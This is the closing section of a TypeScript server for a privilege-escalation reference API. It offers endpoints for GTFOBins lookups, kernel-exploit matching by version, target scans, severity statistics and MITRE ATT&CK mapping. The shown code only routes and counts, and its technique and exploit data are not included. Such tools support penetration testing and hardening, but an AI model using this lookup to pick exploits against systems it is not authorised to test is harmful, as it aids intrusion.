        let bins = [...gtfobinDatabase];

        if (search) {
          bins = bins.filter(b => b.binary.includes(search.toLowerCase()));
        }

        return Response.json({
          count: bins.length,
          binaries: bins
        }, { headers: corsHeaders });
      }

      // Search GTFOBin by binary name
      if (path.startsWith('/api/gtfobins/')) {
        const binaryName = decodeURIComponent(path.split('/')[3]);
        const entry = findGTFOBin(binaryName);

        if (!entry) {
          return Response.json({ 
            error: `Binary '${binaryName}' not found in GTFOBins database`,
            suggestion: "Try searching common binaries: find, vim, python, perl, bash, less, awk"
          }, { status: 404, headers: corsHeaders });
        }

        return Response.json(entry, { headers: corsHeaders });
      }

      // Perform scan
      if (path === '/api/scan' && request.method === 'POST') {
        let body: unknown;
        try {
          body = await request.json();
        } catch {
          return Response.json({ error: 'Invalid JSON body' }, { status: 400, headers: corsHeaders });
        }

        const { target, os, evidence } = body as { target?: string; os?: string; evidence?: Record<string, unknown> };

        // Validate target
        const validation = validateTarget(target);
        if (!validation.valid) {
          return Response.json({ error: validation.error }, { status: 400, headers: corsHeaders });
        }

        const sanitizedTarget = sanitizeInput(target!);
        const sanitizedOS = sanitizeInput(os || 'linux').toLowerCase();

        const result = generateScanResult(sanitizedTarget, sanitizedOS, evidence);

        return Response.json(result, { headers: corsHeaders });
      }

      // Match kernel exploits to version
      if (path === '/api/match-exploits' && request.method === 'POST') {
        let body: unknown;
        try {
          body = await request.json();
        } catch {
          return Response.json({ error: 'Invalid JSON body' }, { status: 400, headers: corsHeaders });
        }

        const { version, os } = body as { version?: string; os?: string };

        if (!version) {
          return Response.json({ error: 'version parameter required' }, { status: 400, headers: corsHeaders });
        }

        const sanitizedVersion = sanitizeInput(String(version));
        const sanitizedOS = sanitizeInput(String(os || 'linux')).toLowerCase();

        const matches = findKernelExploits(sanitizedVersion, sanitizedOS);

        return Response.json({
          input: { version: sanitizedVersion, os: sanitizedOS },
          matchCount: matches.length,
          matches: matches.map(m => ({
            cveId: m.cveId,
            name: m.name,
            severity: m.severity,
            cvssScore: m.cvssScore,
            mitigation: m.mitigation,
            hasExploitCode: !!m.exploitDbId
          }))
        }, { headers: corsHeaders });
      }

      // Statistics
      if (path === '/api/stats') {
        const stats = {
          techniquesByCategory: Object.entries(
            [...linuxPrivescDatabase, ...windowsPrivescDatabase].reduce<Record<string, number>>((acc, t) => {
              acc[t.category] = (acc[t.category] || 0) + 1;
              return acc;
            }, {})
          ).sort(([,a], [,b]) => b - a),
          techniquesBySeverity: {
            critical: [...linuxPrivescDatabase, ...windowsPrivescDatabase].filter(t => t.severity === 'critical').length,
            high: [...linuxPrivescDatabase, ...windowsPrivescDatabase].filter(t => t.severity === 'high').length,
            medium: [...linuxPrivescDatabase, ...windowsPrivescDatabase].filter(t => t.severity === 'medium').length,
            low: [...linuxPrivescDatabase, ...windowsPrivescDatabase].filter(t => t.severity === 'low').length
          },
          exploitsByOS: {
            linux: kernelExploitDatabase.filter(e => e.os === 'linux').length,
            windows: kernelExploitDatabase.filter(e => e.os === 'windows').length,
            macos: kernelExploitDatabase.filter(e => e.os === 'macos').length
          },
          averageCVSS: (
            [...linuxPrivescDatabase, ...windowsPrivescDatabase].reduce((sum, t) => sum + (t.cvssScore || 0), 0) /
            [...linuxPrivescDatabase, ...windowsPrivescDatabase].length
          ).toFixed(1)
        };

        return Response.json(stats, { headers: corsHeaders });
      }

      // MITRE ATT&CK mapping
      if (path === '/api/mitre') {
        const mitreMap = [...linuxPrivescDatabase, ...windowsPrivescDatabase]
          .reduce<Record<string, {count: number; techniques: string[]}>>((acc, t) => {
            if (!acc[t.mitreTtp]) {
              acc[t.mitreTtp] = { count: 0, techniques: [] };
            }
            acc[t.mitreTtp].count++;
            acc[t.mitreTtp].techniques.push(t.id);
            return acc;
          }, {});

        return Response.json(mitreMap, { headers: corsHeaders });
      }

      // 404
      return Response.json({
        error: 'Endpoint not found',
        availableEndpoints: [
          'GET /health',
          'GET /api/techniques',
          'GET /api/techniques/{id}',
          'GET /api/exploits',
          'GET /api/gtfobins',
          'GET /api/gtfobins/{binary}',
          'POST /api/scan',
          'POST /api/match-exploits',
          'GET /api/stats',
          'GET /api/mitre'
        ]
      }, { status: 404, headers: corsHeaders });

    } catch (error) {
      console.error('[Privesc DB Error]:', error);
      return Response.json({
        error: 'Internal server error',
        message: error instanceof Error ? error.message : 'Unknown error'
      }, { status: 500, headers: corsHeaders });
    }
  }
});

console.log(`[PrivEsc DB] Running on port ${PORT}`);
console.log(`[PrivEsc DB] Loaded ${linuxPrivescDatabase.length} Linux techniques`);
console.log(`[PrivEsc DB] Loaded ${windowsPrivescDatabase.length} Windows techniques`);
console.log(`[PrivEsc DB] Loaded ${kernelExploitDatabase.length} kernel exploits`);
console.log(`[PrivEsc DB] Loaded ${gtfobinDatabase.length} GTFOBins entries`);

export { server };
